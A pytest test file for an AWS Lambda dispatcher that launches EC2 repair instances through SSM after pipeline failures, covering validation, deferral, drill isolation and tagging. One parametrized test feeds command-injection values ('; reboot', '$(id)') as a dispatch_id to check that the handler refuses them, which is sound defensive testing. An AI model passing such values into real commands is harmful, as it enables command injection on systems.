    assert not hasattr(idx._test_ec2, "create_tags_attempts")


def test_post_launch_ssm_failure_terminates_instance_returns_clean_false(monkeypatch):
    idx = _load(
        monkeypatch,
        launch_impl=lambda types_, subnets, **kw: "i-orphan",  # noqa: E731
        env={"SF_WATCH_DISPATCH_ENABLED": "true"},
    )

    def _boom_send(**kw):
        raise RuntimeError("SSM SendCommand failed")

    idx._test_ssm.send_command = _boom_send
    out = idx.handler(_event(), None)
    assert out["launched"] is False
    assert out["reason"] == "post_launch_failed"
    assert out["instance_id"] == "i-orphan"
    # The just-launched box was terminated (not orphaned), and the handler
    # still returned a clean result instead of raising.
    assert idx._test_ec2.terminated == ["i-orphan"]


def test_malformed_run_date_returns_clean_false_not_raise(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(run_date="not-a-date"), None)
    assert out["launched"] is False
    assert out["reason"] == "invalid_event"
    assert idx._test_ssm.sent == []


def test_malformed_execution_arn_returns_clean_false(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(execution_arn="not-an-arn"), None)
    assert out["launched"] is False
    assert out["reason"] == "invalid_event"


def test_missing_pipeline_name_returns_clean_false(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    event = _event()
    del event["pipeline_name"]
    out = idx.handler(event, None)
    assert out["launched"] is False
    assert out["reason"] == "invalid_event"


def test_missing_optional_fields_still_launches(monkeypatch):
    # failed_state/failed_state_detail/cause/watch_log_key/state_machine_arn/
    # is_preflight are all optional — only pipeline_name/cadence_slug/
    # execution_arn/run_date are required (mirrors overseer_spot_bootstrap.sh's
    # own FATAL checks).
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    event = _event()
    for optional in (
        "state_machine_arn", "failed_state", "failed_state_detail", "cause",
        "watch_log_key", "is_preflight",
    ):
        del event[optional]
    out = idx.handler(event, None)
    assert out["launched"] is True


# ── config#2270: force_on_demand relaunch (mid-run spot-reclaim coverage) ────


def test_force_on_demand_threads_through_to_launch(monkeypatch):
    """The reclaim checker's relaunch payload carries force_on_demand:"true" —
    launch_with_fallback (nousergon-lib v0.106.0) must go STRAIGHT to
    on-demand, never trying spot first."""
    seen = []

    def _launch(types_, subnets, **kw):
        seen.append(kw.get("spot"))
        return "i-ondemand-relaunch"

    idx = _load(monkeypatch, launch_impl=_launch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(force_on_demand="true"), None)
    assert out["launched"] is True
    assert out["market"] == "on-demand"
    assert out["force_on_demand"] is True
    assert seen == [False]  # single attempt, spot=False — no spot try at all


def test_force_on_demand_defaults_false_spot_first(monkeypatch):
    seen = []

    def _launch(types_, subnets, **kw):
        seen.append(kw.get("spot"))
        return "i-spot"

    idx = _load(monkeypatch, launch_impl=_launch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(), None)
    assert out["launched"] is True
    assert out["market"] == "spot"
    assert out["force_on_demand"] is False
    assert seen == [True]


def test_force_on_demand_malformed_returns_clean_false(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(force_on_demand="yes-please"), None)
    assert out["launched"] is False
    assert out["reason"] == "invalid_event"
    assert idx._test_ssm.sent == []


def test_defer_payload_carries_force_on_demand(monkeypatch):
    """A deferred re-invoke must not lose the on-demand escalation: the
    one-shot schedule's payload carries force_on_demand through, so the
    relaunch stays on-demand when it finally fires."""
    idx = _load(
        monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        running_instances={
            ("saturday", "ne-weekly-freshness-pipeline", "2026-07-11"): ["i-still-dying"],
        },
    )
    out = idx.handler(_event(force_on_demand="true"), _FakeContext())
    assert out["reason"] == "deferred"
    (sched,) = idx._test_scheduler.created
    payload = json.loads(sched["Target"]["Input"])
    assert payload["force_on_demand"] == "true"


def test_disabled_flag_short_circuits(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "false"})
    out = idx.handler(_event(), None)
    assert out["launched"] is False
    assert out["reason"] == "disabled"
    assert idx._test_ssm.sent == []


def test_deploy_sh_launch_config_pins_match_index_defaults(monkeypatch):
    """LOCKSTEP GUARD (config#2265): deploy.sh pins SF_WATCH_AMI_ID /
    SF_WATCH_SECURITY_GROUP / SF_WATCH_SUBNETS into the deployed Lambda env —
    the observable source of truth sf-watch-reclaim-sweep-handler reads to verify the
    launch config (AMI/SG/subnets) still exists twice daily. The pins MUST
    equal this module's own in-code defaults, or the probe would verify a
    DIFFERENT launch config than the one an env-stripped dispatcher would
    actually launch with. Mirrors the probe's own EXPECTED_PIPELINE_NAMES
    source-text lockstep guard."""
    for var in ("SF_WATCH_AMI_ID", "SF_WATCH_SECURITY_GROUP", "SF_WATCH_SUBNETS"):
        monkeypatch.delenv(var, raising=False)
    idx = _load(monkeypatch)

    deploy_sh = open(os.path.join(os.path.dirname(__file__), "deploy.sh")).read()
    pins = {}
    for var in ("LAUNCH_AMI_ID", "LAUNCH_SECURITY_GROUP", "LAUNCH_SUBNETS"):
        m = re.search(rf'^{var}="([^"]+)"$', deploy_sh, re.M)
        assert m is not None, (
            f"deploy.sh no longer pins {var} — the liveness probe would alert "
            "a MISSING launch-config key on every run after the next deploy"
        )
        pins[var] = m.group(1)

    assert pins["LAUNCH_AMI_ID"] == idx.AMI_ID
    assert pins["LAUNCH_SECURITY_GROUP"] == idx.SECURITY_GROUP
    assert [s.strip() for s in pins["LAUNCH_SUBNETS"].split(",")] == idx.SUBNETS

    # And the env JSON template actually carries all three pins into the
    # deployed env (both the bootstrap create AND the every-deploy update use
    # lambda_env_json).
    for env_key in ("SF_WATCH_AMI_ID", "SF_WATCH_SECURITY_GROUP", "SF_WATCH_SUBNETS"):
        assert f'\\"{env_key}\\"' in deploy_sh or f'"{env_key}"' in deploy_sh, (
            f"deploy.sh's lambda_env_json no longer sets {env_key}"
        )


# ── config#2223: weekly synthetic canary drill ───────────────────────────────


def _drill_event(**overrides):
    """Mirror of the static EventBridge Scheduler Input deploy.sh's --bootstrap
    wires (run_date deliberately absent — the handler ALWAYS synthesizes it)."""
    base = {
        "is_drill": "true",
        "pipeline_name": "ne-weekly-freshness-pipeline",
        "cadence_slug": "saturday",
        "execution_arn": "arn:aws:states:us-east-1:123456789012:execution:ne-weekly-freshness-pipeline:canary-drill",
        "cause": "synthetic weekly canary drill of the dispatch pipe (config#2223) - not a real failure",
    }
    base.update(overrides)
    return base


def _expected_drill_run_date():
    from datetime import datetime, timezone
    return f"drill-{datetime.now(timezone.utc):%Y-%m-%d}"


def test_drill_event_launches_with_drill_scoped_run_date_and_drill_tag(monkeypatch):
    """The happy path the weekly canary exists to verify: a drill payload
    round-trips the REAL launch pipe (spot launch + tags + SSM bootstrap),
    with the drill-scoped run_date threaded everywhere a real run_date would
    be, plus the sf-watch-drill discriminator tag."""
    calls = {}

    def _launch(types_, subnets, **kw):
        calls["extra_tags"] = kw.get("extra_tags")
        return "i-stub"

    idx = _load(monkeypatch, launch_impl=_launch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_drill_event(), None)
    drill_date = _expected_drill_run_date()
    assert out["launched"] is True
    assert out["is_drill"] is True
    assert out["run_date"] == drill_date
    # Tags: the normal discriminator triple (run_date drill-scoped) PLUS the
    # drill marker tag fleet consumers filter on — all riding the SAME
    # RunInstances call as the launch (config#2292 root fix).
    # I5751/I5727: launch_with_fallback tags every launch with
    # LaunchMarket/LaunchReason, so assert the caller's own tags by key
    # rather than exact-dict equality — the contract is "these tags ride
    # RunInstances", never "nothing else may".
    assert calls["extra_tags"]["sf-watch-cadence"] == "saturday"
    assert calls["extra_tags"]["sf-watch-pipeline"] == "ne-weekly-freshness-pipeline"
    assert calls["extra_tags"]["sf-watch-run-date"] == drill_date
    assert calls["extra_tags"]["sf-watch-drill"] == "true"
    assert calls["extra_tags"]["LaunchMarket"] == "spot"
    assert calls["extra_tags"]["LaunchReason"] == "spot_ok"
    cmd = idx._test_ssm.sent[0]["Parameters"]["commands"][0]
    assert 'export SF_IS_DRILL="true"' in cmd
    assert f'export SF_RUN_DATE="{drill_date}"' in cmd
    # The synthesized watch_log_key is drill-scoped too (never a real key).
    assert f'export SF_WATCH_LOG_KEY="consolidated/saturday_sf_watch/{drill_date}.json"' in cmd


def test_drill_run_date_is_synthesized_never_taken_from_payload(monkeypatch):
    """ISOLATION INVARIANT (see index.DRILL_RUN_DATE_PREFIX): even a payload
    that smuggles a real run_date into a drill gets the code-synthesized
    drill run_date — no payload can point a drill at a real dispatch's
    lock/marker/watch-log keys."""
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_drill_event(run_date="2026-07-11"), None)
    assert out["launched"] is True
    assert out["run_date"] == _expected_drill_run_date()
    cmd = idx._test_ssm.sent[0]["Parameters"]["commands"][0]
    assert 'export SF_RUN_DATE="2026-07-11"' not in cmd


def test_drill_run_date_can_never_collide_with_a_real_run_date(monkeypatch):
    """Pins the structural non-collision every drill-vs-real isolation claim
    rests on (index.DRILL_RUN_DATE_PREFIX comment): a real run_date always
    matches _RUN_DATE_RE, a drill run_date never does — so the concurrency
    lock, completion-marker key, watch-log key, and the saturday dispatcher's
    config#2269 per-run_date budget can never mix the two."""
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    drill_date = _expected_drill_run_date()
    assert drill_date.startswith(idx.DRILL_RUN_DATE_PREFIX)
    assert idx._RUN_DATE_RE.match("2026-07-11")
    assert not idx._RUN_DATE_RE.match(drill_date)


def test_drill_concurrent_skip_never_defers(monkeypatch):
    """A drill is not a repair: a live drill box for the same day skips
    cleanly — it must NOT mint a defer-not-drop one-shot schedule (that
    machinery exists so REAL failures are never dropped)."""
    drill_date = _expected_drill_run_date()
    idx = _load(
        monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        running_instances={
            ("saturday", "ne-weekly-freshness-pipeline", drill_date): ["i-drill-live"],
        },
    )
    out = idx.handler(_drill_event(), _FakeContext())
    assert out["launched"] is False
    assert out["reason"] == "drill_concurrent_skip"
    assert out["is_drill"] is True
    assert out["existing_instance_ids"] == ["i-drill-live"]
    assert idx._test_scheduler.created == []
    assert idx._test_ssm.sent == []


def test_real_dispatch_is_not_blocked_by_a_live_drill_box(monkeypatch):
    """The other direction of the isolation invariant: a live drill box holds
    only the drill-scoped lock key, so a real failure for the same
    (cadence, pipeline) on the same day still launches."""
    drill_date = _expected_drill_run_date()
    idx = _load(
        monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        running_instances={
            ("saturday", "ne-weekly-freshness-pipeline", drill_date): ["i-drill-live"],
        },
    )
    out = idx.handler(_event(), None)
    assert out["launched"] is True


def test_malformed_is_drill_returns_clean_false(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_drill_event(is_drill="yes-please"), None)
    assert out["launched"] is False
    assert out["reason"] == "invalid_event"
    assert idx._test_ssm.sent == []


def test_non_drill_dispatch_carries_no_drill_tag_and_is_drill_false(monkeypatch):
    calls = {}

    def _launch(types_, subnets, **kw):
        calls["extra_tags"] = kw.get("extra_tags")
        return "i-stub"

    idx = _load(monkeypatch, launch_impl=_launch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(), None)
    assert out["launched"] is True
    assert out["is_drill"] is False
    assert "sf-watch-drill" not in calls["extra_tags"]
    cmd = idx._test_ssm.sent[0]["Parameters"]["commands"][0]
    assert 'export SF_IS_DRILL="false"' in cmd


# ── alpha-engine-config-I8045 — a designed skip is not a recovery ─────────
#
# `ne-weekly-freshness-pipeline`'s cron fires THU-SAT and the run-day gate
# self-selects the one correct day. Captured live 2026-08-21: the 08-20 and
# 08-21 scheduled executions both terminated SUCCEEDED in 3.5s / 5.7s at
# `WeeklyRunDaySkip`, entering five states and dispatching nothing.
#
# The deferred path re-checks the state machine minutes-to-hours after a real
# failure — precisely the window a THU/FRI gate-out lands in. Reading it as
# "recovered" stands the repair dispatch down and leaves the real failure
# unrepaired, while reporting success.

_WEEKLY_EXEC = "arn:aws:states:us-east-1:123456789012:execution:ne-weekly-freshness-pipeline"


def test_a_run_day_gate_out_is_not_a_recovery_and_the_repair_still_dispatches(monkeypatch):
    launched = []
    idx = _load(
        monkeypatch,
        launch_impl=lambda types_, subnets, **kw: launched.append(True) or "i-new",  # noqa: E731
        env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        sfn=_FakeSfn(
            executions=[
                {"executionArn": f"{_WEEKLY_EXEC}:gate-out", "status": "SUCCEEDED"},
                {"executionArn": f"{_WEEKLY_EXEC}:run-1", "status": "FAILED"},
            ],
            terminal_states={f"{_WEEKLY_EXEC}:gate-out": "WeeklyRunDaySkip"},
        ),
    )
    out = idx.handler(_event(defer_generation=1), _FakeContext())
    assert out.get("reason") != "recovered", (
        "a 3-second WeeklyRunDaySkip must never stand the repair dispatch down"
    )
    assert launched == [True], "the repair box must still launch"
    # And the dispatch must NOT be retargeted at the gate-out — a skip has no
    # failure for the repair agent to diagnose.
    (sent,) = idx._test_ssm.sent
    assert "gate-out" not in json.dumps(sent)


def test_a_genuine_success_is_still_a_recovery(monkeypatch):
    """The inverse failure. Treating every SUCCEEDED as a skip would launch a
    repair box against a healthy pipeline on every deferred invocation."""
    launched = []
    idx = _load(
        monkeypatch,
        launch_impl=lambda types_, subnets, **kw: launched.append(True) or "i-new",  # noqa: E731
        env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        sfn=_FakeSfn(
            executions=[{"executionArn": f"{_WEEKLY_EXEC}:real", "status": "SUCCEEDED"}],
            terminal_states={f"{_WEEKLY_EXEC}:real": "WriteCompletionMarker"},
        ),
    )
    out = idx.handler(_event(defer_generation=1), _FakeContext())
    assert out["reason"] == "recovered"
    assert launched == []


def test_the_shell_run_terminal_is_also_a_declared_skip(monkeypatch):
    """`ShellRunComplete` is the Friday-PM preflight-only terminal: green,
    no completion marker, no artifacts. Also not a recovery."""
    launched = []
    idx = _load(
        monkeypatch,
        launch_impl=lambda types_, subnets, **kw: launched.append(True) or "i-new",  # noqa: E731
        env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        sfn=_FakeSfn(
            executions=[
                {"executionArn": f"{_WEEKLY_EXEC}:shell", "status": "SUCCEEDED"},
                {"executionArn": f"{_WEEKLY_EXEC}:run-1", "status": "FAILED"},
            ],
            terminal_states={f"{_WEEKLY_EXEC}:shell": "ShellRunComplete"},
        ),
    )
    idx.handler(_event(defer_generation=1), _FakeContext())
    assert launched == [True]


def test_a_broken_history_read_degrades_to_the_pre_i8045_reading(monkeypatch):
    """Fail-safe posture, stated. A broken check must not invent a repair
    dispatch; it degrades to treating the success as real, which is exactly
    what this code did before, and logs."""
    launched = []
    idx = _load(
        monkeypatch,
        launch_impl=lambda types_, subnets, **kw: launched.append(True) or "i-new",  # noqa: E731
        env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        sfn=_FakeSfn(
            executions=[{"executionArn": f"{_WEEKLY_EXEC}:x", "status": "SUCCEEDED"}],
            history_error=RuntimeError("AccessDenied"),
        ),
    )
    out = idx.handler(_event(defer_generation=1), _FakeContext())
    assert out["reason"] == "recovered"
    assert launched == []


def test_only_one_extra_api_call_and_only_on_a_succeeded_latest(monkeypatch):
    """A RUNNING or FAILED latest must not pay for a history read."""
    idx = _load(
        monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        sfn=_FakeSfn(executions=[{"executionArn": f"{_WEEKLY_EXEC}:r", "status": "RUNNING"}]),
    )
    idx.handler(_event(defer_generation=1), _FakeContext())
    assert idx._test_sfn.history_calls == []


# ── alpha-engine-config-I13712: a crucible v2 weekly arc is not a Step Function ──


_V2_DISPATCH_ID = "0123456789abcdef0123456789abcdef"


def _v2_event(**overrides):
    base = {
        "pipeline_name": "crucible-v2-weekly",
        "cadence_slug": "crucible_weekly",
        "dispatch_id": _V2_DISPATCH_ID,
        "run_date": "2026-11-13",
        # The crucible-v2 dispatcher names the failed JOB; the failing stage
        # (e.g. `experiment.grade[s]`) is read from the store by the charter.
        "failed_state": "weekly",
        "cause": "failed: exit 1",
        "failed_state_detail": "TurnoverBudgetError: [s] turnover 0.42 > budget 0.30",
        "watch_log_key": "consolidated/crucible_weekly_sf_watch/2026-11-13.json",
    }
    base.update(overrides)
    return base


def test_a_v2_weekly_failure_launches_named_by_its_dispatch_id(monkeypatch):
    calls = {}

    def _launch(types_, subnets, **kw):
        calls["extra_tags"] = kw.get("extra_tags")
        return "i-v2"

    idx = _load(monkeypatch, launch_impl=_launch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_event(), None)
    assert out["launched"] is True, out
    assert out["pipeline_name"] == "crucible-v2-weekly"
    cmd = idx._test_ssm.sent[0]["Parameters"]["commands"][0]
    assert 'export SF_PIPELINE="crucible-v2-weekly"' in cmd
    assert f'export SF_DISPATCH_ID="{_V2_DISPATCH_ID}"' in cmd
    # No Step Function exists, so neither ARN is exported with a value.
    assert 'export SF_EXECUTION_ARN=""' in cmd
    assert 'export SF_STATE_MACHINE_ARN=""' in cmd
    assert 'export SF_RUN_DATE="2026-11-13"' in cmd
    # The dispatch id is the run's cost-attribution identity.
    assert calls["extra_tags"]["execution-id"] == _V2_DISPATCH_ID
    assert calls["extra_tags"]["sf-watch-pipeline"] == "crucible-v2-weekly"


def test_a_redispatched_v2_box_is_named_by_its_suffixed_dispatch_id(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_event(dispatch_id=_V2_DISPATCH_ID + "-r2"), None)
    assert out["launched"] is True, out


@pytest.mark.parametrize("bad", ["", "not-hex", _V2_DISPATCH_ID + "; reboot", "$(id)"])
def test_a_v2_weekly_event_without_a_clean_dispatch_id_is_refused(monkeypatch, bad):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_event(dispatch_id=bad), None)
    assert out == {"launched": False, "reason": "invalid_event", "error": out["error"]}
    assert idx._test_ssm.sent == []


@pytest.mark.parametrize("field", ["execution_arn", "state_machine_arn"])
def test_a_v2_weekly_event_carrying_an_arn_is_refused(monkeypatch, field):
    """A v2 arc has no state machine; an ARN in its event is a wiring bug and
    must not reach the charter as something to read."""
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_event(**{field: "any-value-at-all"}), None)
    assert out["launched"] is False and out["reason"] == "invalid_event"


def test_an_sf_pipeline_still_requires_its_execution_arn(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_event(execution_arn="", dispatch_id=_V2_DISPATCH_ID), None)
    assert out["launched"] is False and out["reason"] == "invalid_event"


def test_a_deferred_v2_weekly_relaunch_never_asks_step_functions(monkeypatch):
    """No state machine to re-check: a deferred v2 dispatch proceeds, and the
    charter stands down itself if the arc already reads ok."""
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_event(defer_generation=1), _FakeContext())
    assert out["launched"] is True, out
    assert idx._test_sfn.calls == []


def test_a_v2_weekly_defer_carries_the_dispatch_id_forward(monkeypatch):
    idx = _load(
        monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        running_instances={("crucible_weekly", "crucible-v2-weekly", "2026-11-13"): ["i-live"]},
    )
    out = idx.handler(_v2_event(), _FakeContext())
    assert out["reason"] == "deferred"
    (sched,) = idx._test_scheduler.created
    payload = json.loads(sched["Target"]["Input"])
    assert payload["dispatch_id"] == _V2_DISPATCH_ID
    assert payload["execution_arn"] == ""


# ── alpha-engine-config-I15802: a crucible v2 trading fault wakes the same fixer ──


def _v2_trading_event(**overrides):
    # The 12-09 late start: the market-open notice said the book was missing.
    return _v2_event(**{
        "pipeline_name": "crucible-v2-trading",
        "cadence_slug": "crucible_trading",
        "run_date": "2026-12-09",
        "failed_state": "book-missing",
        "cause": "book-missing: *Market OPEN — v2 trading day 2026-12-09 (Wed)*",
        "failed_state_detail": "❌ No order book for 2026-12-08",
        "watch_log_key": "consolidated/crucible_trading_sf_watch/2026-12-09.json",
        **overrides,
    })


def test_a_v2_trading_fault_launches_named_by_its_dispatch_id(monkeypatch):
    calls = {}

    def _launch(types_, subnets, **kw):
        calls["extra_tags"] = kw.get("extra_tags")
        return "i-v2t"

    idx = _load(monkeypatch, launch_impl=_launch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_trading_event(), None)
    assert out["launched"] is True, out
    cmd = idx._test_ssm.sent[0]["Parameters"]["commands"][0]
    assert 'export SF_PIPELINE="crucible-v2-trading"' in cmd
    assert 'export SF_CADENCE_SLUG="crucible_trading"' in cmd
    assert f'export SF_DISPATCH_ID="{_V2_DISPATCH_ID}"' in cmd
    assert 'export SF_EXECUTION_ARN=""' in cmd
    assert calls["extra_tags"]["sf-watch-pipeline"] == "crucible-v2-trading"


@pytest.mark.parametrize("field", ["execution_arn", "state_machine_arn"])
def test_a_v2_trading_event_carrying_an_arn_is_refused(monkeypatch, field):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_trading_event(**{field: "any-value-at-all"}), None)
    assert out["launched"] is False and out["reason"] == "invalid_event"


def test_a_v2_trading_event_without_a_dispatch_id_is_refused(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_trading_event(dispatch_id=""), None)
    assert out["launched"] is False and out["reason"] == "invalid_event"


def test_a_deferred_v2_trading_relaunch_never_asks_step_functions(monkeypatch):
    idx = _load(monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"})
    out = idx.handler(_v2_trading_event(defer_generation=1), _FakeContext())
    assert out["launched"] is True, out
    assert idx._test_sfn.calls == []


def test_a_deferred_relaunch_carries_the_dispatch_run_id_forward(monkeypatch):
    """alpha-engine-config-I7082: the deferred box is the same dispatch, so it
    must still export the router's ledger key rather than an honest null."""
    idx = _load(
        monkeypatch, env={"SF_WATCH_DISPATCH_ENABLED": "true"},
        running_instances={
            ("saturday", "ne-weekly-freshness-pipeline", "2026-07-11"): ["i-already-running"],
        },
    )
    key = "overseer/dispatch_ledger/2026-07-11/120000-sf-watch-abcd1234.json"
    out = idx.handler(_event(dispatch_run_id=key), _FakeContext())
    assert out["reason"] == "deferred"
    (sched,) = idx._test_scheduler.created
    assert json.loads(sched["Target"]["Input"])["dispatch_run_id"] == key


def test_dispatch_run_id_export_is_shell_safe_and_optional(monkeypatch):
    index = _load(monkeypatch)
    fields = {"cause": "", "failed_state_detail": "", "pipeline_name": "p",
              "cadence_slug": "c", "state_machine_arn": "", "execution_arn": "",
              "dispatch_id": "", "run_date": "", "failed_state": "",
              "watch_log_key": "", "is_preflight": "false", "is_drill": "false",
              "model": "", "dispatch_run_id": "ledger/it's-safe.json"}
    command = index._bootstrap_command(fields, "token")
    assert "export OVERSEER_DISPATCH_RUN_ID='ledger/it'\"'\"'s-safe.json'" in command
    fields.pop("dispatch_run_id")
    assert "export OVERSEER_DISPATCH_RUN_ID=''" in index._bootstrap_command(fields, "token")
